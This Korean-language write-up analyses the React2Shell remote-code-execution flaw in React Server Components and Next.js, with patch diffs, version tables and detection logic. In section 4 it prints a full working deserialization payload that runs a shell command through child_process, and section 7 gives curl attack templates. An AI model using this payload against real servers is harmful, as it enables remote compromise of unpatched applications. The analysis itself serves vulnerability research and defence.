# React2Shell (CVE-2025-55182 / CVE-2025-66478) 분석

## 1. 배경 지식

### React Server Components (RSC)란?
React 19에서 도입된 기능으로, 컴포넌트를 **서버에서 렌더링**하고 결과를 클라이언트로 전송하는 방식.

```
[기존 React]
브라우저에서 JavaScript 실행 → DOM 렌더링

[React Server Components]
서버에서 컴포넌트 실행 → 결과를 "Flight" 형식으로 직렬화 → 클라이언트로 전송
```

### Flight Protocol이란?
RSC가 서버↔클라이언트 간 데이터를 주고받는 **직렬화/역직렬화 프로토콜**.

```
서버 → 클라이언트: 컴포넌트 렌더링 결과를 Flight 형식으로 인코딩
클라이언트 → 서버: Server Action 호출 시 Flight 형식으로 데이터 전송
```

### Next.js와의 관계
```
Next.js 15.x / 16.x
    └── App Router (기본 활성화)
           └── React Server Components 사용
                  └── react-server-dom-webpack (Flight 프로토콜 구현)
                         └── ⚠️ 취약점 발생 지점
```

---

## 2. 취약점 원리

### 핵심: 안전하지 않은 역직렬화 (Insecure Deserialization)

클라이언트가 보낸 Flight 페이로드를 서버가 역직렬화할 때, **객체의 프로토타입 체인을 조작**할 수 있음.

### 취약한 코드 (패치 전)
```javascript
// react-server-dom-webpack 내부
return moduleExports[metadata[NAME]];  // 검증 없이 직접 접근
```

### 패치된 코드 (수정 후)
```javascript
if (hasOwnProperty.call(moduleExports, metadata[NAME])) {
  return moduleExports[metadata[NAME]];  // 프로토타입 체인 접근 차단
}
```

### 공격 흐름
```
1. 공격자가 조작된 Flight 페이로드 전송
2. 서버가 페이로드 역직렬화
3. 가짜 Chunk 객체의 "then" 메서드 실행됨 (Promise처럼 처리)
4. 공격자가 _response 객체 조작
5. Function() 생성자 접근 → 임의 코드 실행
```

---

## 3. E{"digest" 응답의 의미

### 왜 이게 취약점 증거인가?

```
요청: POST / with Next-Action header + malformed payload
응답: E{"digest":"1475133279"}
```

#### E = Error
Flight 프로토콜에서 `E`로 시작하는 응답은 **서버 측 에러**를 의미.

#### digest = 에러 식별자
`digest`는 Next.js가 에러를 추적하기 위해 생성하는 해시값.

#### 왜 취약한 버전만 이 응답을 주는가?

```
[취약한 버전 - 15.0.4]
1. Next-Action 헤더 확인 → Server Action으로 처리 시도
2. Flight 페이로드 파싱 시도
3. 잘못된 형식이지만 파싱 로직 진입
4. 에러 발생 → E{"digest":"..."} 반환

[패치된 버전 - 15.1.9+]
1. Next-Action 헤더 확인
2. 페이로드 검증 강화 (프로토타입 체인 접근 차단)
3. 조작된 페이로드는 조기 차단
4. 다른 형태의 에러 또는 정상 응답
```

### 스캐너 동작 원리
```python
# 취약점 스캐너 로직 (의사 코드)
response = send_malformed_flight_payload(target)
if response.status == 500 and 'E{"digest"' in response.body:
    print("VULNERABLE to CVE-2025-55182")
```

---

## 4. 페이로드 구조 분석

### 공격 페이로드
```json
{
  "0": "$1",
  "1": {
    "status": "resolved_model",
    "reason": 0,
    "_response": "$4",
    "value": "{\"then\":\"$3:map\",\"0\":{\"then\":\"$B3\"},\"length\":1}",
    "then": "$2:then"
  },
  "2": "$@3",
  "3": [],
  "4": {
    "_prefix": "require('child_process').execSync('id')//",
    "_formData": {"get": "$3:constructor:constructor"},
    "_chunks": "$2:_response:_chunks"
  }
}
```

### 각 부분의 역할

| 키 | 역할 |
|----|------|
| `0` → `$1` | 체인 시작점, chunk 1 참조 |
| `1.then` → `$2:then` | Promise 체인 트리거 |
| `3` → `[]` | 빈 배열 - `[].constructor.constructor` = `Function` |
| `4._formData.get` | `$3:constructor:constructor` = `Function()` 생성자 |
| `4._prefix` | **실제 실행될 악성 코드** |

### 실행 흐름
```
_formData.get('_prefix' + obj)
    ↓
Function('require("child_process").execSync("id")//' + obj)
    ↓
새 함수 생성 및 실행
    ↓
서버에서 'id' 명령 실행됨
```

---

## 5. 영향받는 버전

### React (CVE-2025-55182)
| 패키지 | 취약 버전 | 패치 버전 |
|--------|----------|----------|
| react-server-dom-webpack | 19.0.0, 19.1.0, 19.1.1, 19.2.0 | 19.0.1, 19.1.2, 19.2.1 |
| react-server-dom-turbopack | 동일 | 동일 |
| react-server-dom-parcel | 동일 | 동일 |

### Next.js (CVE-2025-66478)
| 취약 버전 | 패치 버전 |
|----------|----------|
| 15.0.4 | 15.1.9 |
| 15.1.8 | 15.2.6 |
| 15.2.5 | 15.3.6 |
| 15.3.5 | 15.4.8 |
| 15.4.7 | 15.5.7 |
| 15.5.6 | 16.0.7 |
| 16.0.6 | - |

### 영향받지 않는 환경
- Next.js 13.x, 14.x (stable)
- Pages Router만 사용하는 경우
- Edge Runtime
- React 18.x 이하

---

## 6. 두 CVE의 관계

```
CVE-2025-55182 (React RSC)
    │
    │ React Server Components의 Flight 프로토콜 취약점
    │ = 근본 원인 (Root Cause)
    │
    ▼
CVE-2025-66478 (Next.js)
    │
    │ Next.js가 내부적으로 취약한 RSC 사용
    │ = 파생 취약점 (Downstream)
    │
    ▼
실제로는 같은 취약점, 별도 CVE 부여됨
(CVE-2025-66478은 이후 duplicate로 reject됨)
```

---

## 7. 공격 난이도 비교

| 환경 | 난이도 | 이유 |
|------|--------|------|
| **Next.js** | 쉬움 | App Router가 기본 활성화, 엔드포인트 자동 노출 |
| **React RSC (커스텀)** | 어려움 | 개발자가 직접 RSC 서버 구성한 경우만 취약, 엔드포인트 탐색 필요 |

### Next.js 공격
```bash
# 아무 Next.js 15.x App Router 앱에 바로 공격 가능
curl -X POST http://target:3000 \
  -H "Next-Action: anything" \
  -H "Content-Type: multipart/form-data" \
  -d [payload]
```

### React RSC 공격
```bash
# 개발자가 만든 RSC 엔드포인트를 먼저 찾아야 함
curl -X POST http://target:3001/custom-rsc-endpoint \
  -H "Content-Type: multipart/form-data" \
  -d [payload]
```

---

## 8. 현재 테스트 환경

```
AWS Lightsail: 43.201.253.41
├── Port 3000: Next.js 15.0.4 (취약)
│   └── 테스트 결과: E{"digest":"1475133279"} ✓
│
└── Port 3001: React RSC 19.0.0 (취약)
    └── react-server-dom-webpack 19.0.0
```

---

## 9. 참고 자료

- [Wiz - React2Shell Deep Dive](https://www.wiz.io/blog/nextjs-cve-2025-55182-react2shell-deep-dive)
- [Datadog - CVE-2025-55182 분석](https://securitylabs.datadoghq.com/articles/cve-2025-55182-react2shell-remote-code-execution-react-server-components/)
- [Next.js 공식 보안 권고](https://nextjs.org/blog/CVE-2025-66478)
- [NVD - CVE-2025-55182](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
